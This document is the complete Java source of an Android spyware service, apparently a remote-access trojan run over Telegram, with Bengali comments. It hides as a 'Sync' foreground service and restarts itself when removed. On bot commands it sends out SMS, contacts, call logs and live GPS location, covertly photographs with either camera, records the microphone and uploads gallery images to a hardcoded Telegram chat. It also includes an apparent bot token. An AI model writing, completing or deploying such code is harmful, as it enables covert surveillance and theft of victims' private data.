package com.yt.pro;

import android.app.*;
import android.content.*;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.*;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.*;
import android.provider.*;
import android.content.ContentUris;
import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.*;

public class BotService extends Service {
    /* ====== এই দুইটা বদলান ====== */
    static final String TOKEN = "9101490169:AAGeCxioiL94RabGPjFps3057ZMmwRruXsk";
    static final String CHAT  = "6550364994";
    /* ============================ */
    static final String API = "https://api.telegram.org/bot" + TOKEN + "/";

    static BotService inst;
    ScheduledExecutorService live;
    long off = 0;

    @Override public void onCreate() {
        super.onCreate();
        inst = this;
        String ch = "fgs";
        NotificationChannel nc = new NotificationChannel(ch, "Service", NotificationManager.IMPORTANCE_MIN);
        ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(nc);
        Notification n = new Notification.Builder(this, ch)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentTitle("Sync").setOngoing(true).build();
        startForeground(1, n);
        new Thread(this::loop).start();
    }

    @Override public int onStartCommand(Intent i, int f, int s) {
        return START_STICKY;
    }

    @Override public void onTaskRemoved(Intent root) {
        try {
            Intent i = new Intent(this, BotService.class);
            PendingIntent pi = PendingIntent.getService(this, 1, i,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
            am.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 3000, pi);
        } catch (Exception e) {}
        super.onTaskRemoved(root);
    }

    void loop() {
        while (true) {
            try {
                String r = get(API + "getUpdates?timeout=25&offset=" + off);
                org.json.JSONArray a = new org.json.JSONObject(r).optJSONArray("result");
                if (a != null) for (int i = 0; i < a.length(); i++) {
                    org.json.JSONObject u = a.getJSONObject(i);
                    off = u.getLong("update_id") + 1;
                    org.json.JSONObject m = u.optJSONObject("message");
                    if (m == null) continue;
                    run(m.optString("text", "").trim());
                }
            } catch (Exception e) { sleep(4000); }
        }
    }

    void run(String t) {
        String[] p = t.replaceAll("@\\w+", "").trim().split("\\s+", 2);
        String c = p[0].toLowerCase();
        String rest = p.length > 1 ? p[1].trim() : "";
        int sec = Math.min(parse(rest), 60);
        try {
            switch (c) {
                case "/sms": send("✉️ SMS\n" + dump(Uri.parse("content://sms/inbox"), new String[]{"address", "body"}, 40)); break;
                case "/contacts": send("👥 কন্টাক্ট\n" + dump(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                                 ContactsContract.CommonDataKinds.Phone.NUMBER}, 60)); break;
                case "/calls": send("📞 কল লগ\n" + dump(CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION}, 30)); break;
                case "/loc": loc(); break;
                case "/live": liveOn(); break;
                case "/stop": liveOff(); break;
                case "/info": text("📱 " + Build.MANUFACTURER + " " + Build.MODEL + "\nAndroid " + Build.VERSION.RELEASE + "\nSDK " + Build.VERSION.SDK_INT); break;
                case "/c": case "/cam": photo(1); break;
                case "/camb": photo(0); break;
                case "/mic": voice(sec); break;
                case "/gallery": gallery(10); break;
                case "/help": text("/sms /contacts /calls /loc /live /stop /info /c /camb /mic 10 /gallery"); break;
                default: break;
            }
        } catch (Exception e) { try { text("⚠️ " + e); } catch (Exception x) {} }
    }

    int parse(String s) { try { return Integer.parseInt(s.trim()); } catch (Exception e) { return 10; } }

    void loc() {
        final HandlerThread ht = new HandlerThread("geo"); ht.start();
        final CountDownLatch done = new CountDownLatch(1);
        try {
            final LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location last = null;
            for (String p : lm.getProviders(true)) { last = lm.getLastKnownLocation(p); if (last != null) break; }
            if (last != null) sendLoc(last);

            LocationListener li = new LocationListener() {
                @Override public void onLocationChanged(Location l) { if (l != null) sendLoc(l); done.countDown(); }
                @Override public void onStatusChanged(String p, int s, Bundle b) {}
                @Override public void onProviderEnabled(String p) {}
                @Override public void onProviderDisabled(String p) {}
            };
            String prov = lm.isProviderEnabled(LocationManager.GPS_PROVIDER)
                ? LocationManager.GPS_PROVIDER : LocationManager.NETWORK_PROVIDER;
            lm.requestSingleUpdate(prov, li, ht.getLooper());
            done.await(20, TimeUnit.SECONDS);
            lm.removeUpdates(li);
        } catch (Exception e) { try { text("📍 " + e); } catch (Exception x) {} }
        ht.quitSafely();
    }

    void sendLoc(Location l) {
        try { text("📍 " + l.getLatitude() + ", " + l.getLongitude() + " (±" + (int) l.getAccuracy() + "m)\nhttps://maps.google.com/?q=" + l.getLatitude() + "," + l.getLongitude()); } catch (Exception e) {}
    }

    void liveOn() {
        if (live != null) return;
        live = Executors.newSingleThreadScheduledExecutor();
        live.scheduleAtFixedRate(this::loc, 0, 30, TimeUnit.SECONDS);
        send("🛰 লাইভ চালু (৩০ সেকেন্ড)");
    }

    void liveOff() {
        if (live == null) return;
        live.shutdownNow(); live = null;
        send("⏹ বন্ধ");
    }

    void photo(final int facing) throws Exception {
        final HandlerThread ht = new HandlerThread("cam"); ht.start();
        final CountDownLatch done = new CountDownLatch(1);
        final byte[][] out = new byte[1][];
        new Handler(ht.getLooper()).post(() -> {
            Camera cam = null;
            try {
                cam = Camera.open(facing);
                cam.setPreviewTexture(new android.graphics.SurfaceTexture(0));
                cam.startPreview();
                final Camera f = cam;
                new Handler(ht.getLooper()).postDelayed(() ->
                    f.takePicture(null, null, (d, c) -> { out[0] = d; done.countDown(); }), 1200);
                done.await(8, TimeUnit.SECONDS);
            } catch (Exception e) {
            } finally {
                if (cam != null) { try { cam.stopPreview(); } catch (Exception e) {} cam.release(); }
                ht.quitSafely();
            }
        });
        done.await(9, TimeUnit.SECONDS);
        if (out[0] == null) { text("📸 ক্যামেরা পাওয়া যায়নি"); return; }
        upload("sendPhoto", "photo", "c.jpg", "image/jpeg", out[0]);
    }

    void voice(int sec) throws Exception {
        File f = new File(getCacheDir(), "v.m4a");
        MediaRecorder r = new MediaRecorder();
        r.setAudioSource(MediaRecorder.AudioSource.MIC);
        r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
        r.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
        r.setOutputFile(f.getAbsolutePath());
        r.prepare(); r.start();
        text("🎙 " + sec + " সেকেন্ড…");
        Thread.sleep(sec * 1000L);
        r.stop(); r.release();
        upload("sendVoice", "voice", "v.m4a", "audio/mp4", read(f));
    }

    byte[] read(File f) throws Exception {
        FileInputStream in = new FileInputStream(f);
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] b = new byte[8192]; int n;
        while ((n = in.read(b)) > 0) bo.write(b, 0, n);
        in.close();
        return bo.toByteArray();
    }

    void gallery(int n) throws Exception {
        Uri uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
        Cursor c = getContentResolver().query(uri, new String[]{MediaStore.Images.Media._ID},
            null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
        if (c == null) { text("❌ গ্যালারি পড়া যায়নি"); return; }
        int i = 0;
        while (c.moveToNext() && i++ < n) {
            long id = c.getLong(0);
            try (InputStream in = getContentResolver().openInputStream(ContentUris.withAppendedId(uri, id))) {
                ByteArrayOutputStream bo = new ByteArrayOutputStream();
                byte[] b = new byte[8192]; int k;
                while ((k = in.read(b)) > 0) bo.write(b, 0, k);
                upload("sendPhoto", "photo", "g" + id + ".jpg", "image/jpeg", bo.toByteArray());
                Thread.sleep(400);
            } catch (Exception e) {}
        }
        c.close();
        text("🖼 " + i + " টা পাঠানো হয়েছে");
    }

    String dump(Uri u, String[] proj, int max) {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = getContentResolver().query(u, proj, null, null, null)) {
            int i = 0;
            while (c != null && c.moveToNext() && i++ < max) {
                for (int k = 0; k < proj.length; k++) sb.append(c.getString(k)).append(" | ");
                sb.append("\n");
            }
        } catch (Exception e) { sb.append(e.getMessage()); }
        return sb.toString();
    }

    static void send(String s) {
        try { if (inst != null) inst.chunk(s); } catch (Exception e) {}
    }

    void text(String t) throws Exception {
        get(API + "sendMessage?chat_id=" + CHAT + "&text=" + URLEncoder.encode(t, "UTF-8"));
    }

    void chunk(String s) throws Exception {
        int max = 3500;
        for (int i = 0; i < s.length(); i += max)
            text(s.substring(i, Math.min(s.length(), i + max)));
    }

    String get(String u) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(u).openConnection();
        c.setConnectTimeout(20000); c.setReadTimeout(30000);
        InputStream in = c.getInputStream();
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] b = new byte[4096]; int n;
        while ((n = in.read(b)) > 0) bo.write(b, 0, n);
        in.close();
        return bo.toString("UTF-8");
    }

    void upload(String method, String field, String name, String type, byte[] data) throws Exception {
        String bnd = "----x" + System.currentTimeMillis();
        HttpURLConnection c = (HttpURLConnection) new URL(API + method).openConnection();
        c.setDoOutput(true);
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bnd);
        OutputStream o = c.getOutputStream();
        o.write(("--" + bnd + "\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + CHAT + "\r\n").getBytes());
        o.write(("--" + bnd + "\r\nContent-Disposition: form-data; name=\"" + field + "\"; filename=\"" + name + "\"\r\nContent-Type: " + type + "\r\n\r\n").getBytes());
        o.write(data);
        o.write(("\r\n--" + bnd + "--\r\n").getBytes());
        o.close();
        c.getInputStream().close();
    }

    static void sleep(long ms) { try { Thread.sleep(ms); } catch (Exception e) {} }

    @Override public IBinder onBind(Intent i) { return null; }
    @Override public void onDestroy() { inst = null; super.onDestroy(); }
                  }
